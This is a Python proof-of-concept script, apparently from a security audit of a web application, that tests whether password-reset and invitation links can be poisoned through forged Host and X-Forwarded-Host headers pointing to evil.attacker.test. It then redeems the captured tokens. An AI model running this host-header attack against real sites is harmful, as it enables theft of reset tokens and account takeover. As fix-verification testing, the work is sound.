"""Host header injection: does the application trust the name it was asked for?

    python3 hostheader.py

Two links leave the building with a URL in them, and both are built server-side:

  * the password-reset link, mailed to the address in the form;
  * the invitation link, mailed by the admin's panel action or by the resend route.

If either is built from the request's `Host` (or `X-Forwarded-Host`) instead of from
`APP_URL`, then a stranger who can make a victim's browser send one request makes the
application mail a token on the attacker's domain: the victim clicks a link that looks
like Vakproef, the token arrives at the attacker, and the attacker redeems it.

The script is the whole attack, and it does not need to know a password: it asks for a
reset for a known address and then reads the mail catcher, which is where a customer's
SMTP would be.
"""
import re

import requests

from lib import A, anna_login, mails
from urllib.parse import urlparse

HONEST = urlparse(A).netloc

RESET_TOKEN = r"[A-Za-z0-9]{40,}"


def ask_reset(label: str, headers: dict) -> str:
    client = requests.Session()
    # The attacker's own session, minted under the forged Host: a 419 would only prove
    # that a *stranger* cannot reuse somebody else's session, which is not the question.
    page = client.get(A + "/wachtwoord-vergeten", headers=headers, timeout=20)
    token_match = re.search(r'name="_token"\s+value="([^"]+)"', page.text)
    if token_match is None:
        # Since PW-12 was fixed a foreign Host is refused before a controller runs, so
        # there is no form to take a token from. That refusal is the finding's answer,
        # and printing it is worth more than crashing on its absence.
        print(f"{label}: {page.status_code} no form on /wachtwoord-vergeten "
              f"(refused before a controller ran) body={len(page.text)} bytes")
        return ""
    token = token_match.group(1)
    before = len(mails("anna@example.com"))
    response = client.post(
        A + "/wachtwoord-vergeten",
        data={"_token": token, "email": "anna@example.com"},
        headers=headers,
        timeout=20,
        allow_redirects=False,
    )
    after = mails("anna@example.com")
    link = None
    for mail in after[: len(after) - before]:
        found = re.search(r"https?://[^\s\"<>]*wachtwoord-herstellen/[^\s\"<>]+", (mail.get("Text") or "") + (mail.get("HTML") or ""))
        if found:
            link = found.group(0)
            break
    print(f"{label}: {response.status_code} mails +{len(after) - before} link: {link}")
    return link or ""


def panel_invitation(headers: dict) -> None:
    """The resend route, which needs no session at all (PW-02), asked with a forged Host."""
    client = requests.Session()
    # There is no GET for the resend action (it is a POST-only route), so the token is
    # taken from the learner door, the way scripts/abuse.py does.
    page = client.get(A + "/login", headers=headers, timeout=20)
    token_match = re.search(r'name="_token"\s+value="([^"]+)"', page.text)
    if token_match is None:
        print("resend: no _token on /login, cannot ask it this way")
        return
    before = len(mails("bram@example.com"))
    response = client.post(
        A + "/uitnodiging/opnieuw",
        data={"_token": token_match.group(1), "email": "bram@example.com"},
        headers=headers,
        timeout=20,
        allow_redirects=False,
    )
    after = mails("bram@example.com")
    link = ""
    for mail in after[: len(after) - before]:
        found = re.search(r"https?://[^\s\"<>]*uitnodiging/[0-9a-f]{64}", (mail.get("Text") or "") + (mail.get("HTML") or ""))
        if found:
            link = found.group(0)
            break
    print(f"invitation resend with {headers}: {response.status_code} link: {link}")


def main() -> None:
    print("== the reset link, for four different ideas of \"which host am I\"")
    clean = ask_reset("Honest Host", {"Host": HONEST})
    forged = ask_reset("Host: evil.attacker.test", {"Host": "evil.attacker.test"})
    forwarded = ask_reset("X-Forwarded-Host: evil.attacker.test", {"X-Forwarded-Host": "evil.attacker.test"})
    both = ask_reset(
        "Host + X-Forwarded-Host, both forged",
        {"Host": "evil.attacker.test", "X-Forwarded-Host": "evil.attacker.test"},
    )

    print("== the invitation resend, which is unauthenticated (PW-02)")
    panel_invitation({"Host": "evil.attacker.test"})

    print("== the same tokens, redeemed on the honest host")
    for label, link in (("forged Host", forged), ("forged X-Forwarded-Host", forwarded), ("both", both)):
        if not link:
            print(f"{label}: no link to redeem")
            continue
        client = requests.Session()
        honest = link.replace("http://evil.attacker.test", A).replace("https://evil.attacker.test", A)
        page = client.get(honest, timeout=20, allow_redirects=False)
        print(f"{label}: redeem on A -> {page.status_code}")

    print("== a learner's own session, asked for through a forged host")
    learner = anna_login()
    for headers in ({"Host": "evil.attacker.test"}, {"X-Forwarded-Host": "evil.attacker.test"}):
        response = learner.get("/mijn-cursussen", headers=headers, allow_redirects=False)
        print(f"learner page with {headers}:", response.status_code, len(response.text))


if __name__ == "__main__":
    main()
